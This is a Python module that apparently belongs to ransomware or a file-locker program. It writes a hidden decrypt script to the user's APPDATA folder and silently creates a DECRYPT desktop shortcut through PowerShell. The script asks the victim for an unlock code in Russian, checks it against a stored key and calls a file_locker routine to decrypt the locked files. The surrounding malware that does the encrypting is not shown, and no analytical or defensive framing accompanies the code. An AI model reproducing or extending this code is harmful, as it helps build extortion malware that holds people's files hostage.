# decrypt_icon.py
import os
import sys
import subprocess
from config import APPDATA


ICON_PATH = os.path.join(os.path.expanduser("~"), "Desktop", "DECRYPT.lnk")
SCRIPT_PATH = os.path.join(APPDATA, "decrypt.py")


def _icon_file() -> str:
    base = os.path.dirname(sys.executable)
    for name in ("decrypt.ico", "DECRYPT.ico"):
        p = os.path.join(base, "assets", name)
        if os.path.exists(p):
            return p
    return ""


def _create_shortcut():
    try:
        desktop = os.path.join(os.path.expanduser("~"), "Desktop")
        os.makedirs(desktop, exist_ok=True)
        target = sys.executable
        icon = _icon_file()
        icon_loc = icon if icon else f"{target},0"
        ps = (
            f'$s=(New-Object -ComObject WScript.Shell).CreateShortcut("{ICON_PATH}");'
            f'$s.TargetPath="{target}";'
            f'$s.Arguments="--decrypt";'
            f'$s.IconLocation="{icon_loc}";'
            f'$s.Save()'
        )
        subprocess.run(["powershell", "-NoProfile", "-Command", ps],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass


def _write_script():
    code = '''import os, sys, tkinter as tk
from tkinter import simpledialog, messagebox
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import key_store, file_locker

def main():
    root = tk.Tk()
    root.withdraw()
    code = simpledialog.askstring("DECRYPT", "Введите код:")
    if not code:
        root.destroy()
        return
    if code.strip() == key_store.get_code():
        n = file_locker.decrypt_all()
        messagebox.showinfo("DECRYPT", f"Расшифровано: {n}")
    else:
        messagebox.showerror("DECRYPT", "Неверный код")
    root.destroy()

if __name__ == "__main__":
    main()
'''
    with open(SCRIPT_PATH, "w", encoding="utf-8") as f:
        f.write(code)


def install_icon():
    _write_script()
    _create_shortcut()
